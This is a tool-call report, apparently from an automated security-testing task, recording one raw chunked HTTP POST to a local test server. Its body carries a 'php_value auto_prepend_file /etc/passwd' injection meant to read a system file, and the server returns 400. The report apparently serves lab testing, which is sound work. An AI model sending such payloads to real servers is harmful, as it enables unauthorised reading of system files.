# Tool Call Report: send_http_request_packet

## Basic Info

- **Tool**: send_http_request_packet
- **Task**: 1-21
- **Identifier**: chunked_php_value_injection
- **Call ID**: 3Ig0ZV7rRmKW79VUeOMXrM3QT1W

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
context-line: 5
https: "no"
match-request: "no"
packet: |-
    POST /post.php?id=EternalBlue HTTP/1.1
    Host: 127.0.0.1:32798
    Transfer-Encoding: chunked
    Content-Type: application/x-www-form-urlencoded

    1a
    php_value auto_prepend_file
    1a
     /etc/passwd
    0
redirect-times: 0
timeout-seconds: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] HTTP REQ [POST] http://127.0.0.1:32798/post.php?id=EternalBlue
[info] 127.0.0.1:32798 is open
[info] response body size: 0
[info] dns cost: 80ns; connect time: 182.897µs; server time(firstByte arrival): 1.134772ms; total: 4.470918ms
[info] HTTP/1.1 400 Bad Request
[info] save req[size:190] to /home/djx/yakit-projects/temp/req-packet-420379211.txt
[info] save rsp[size:8087] to /home/djx/yakit-projects/temp/rsp-packet-1456708878.txt
``````````

## STDERR

(empty)
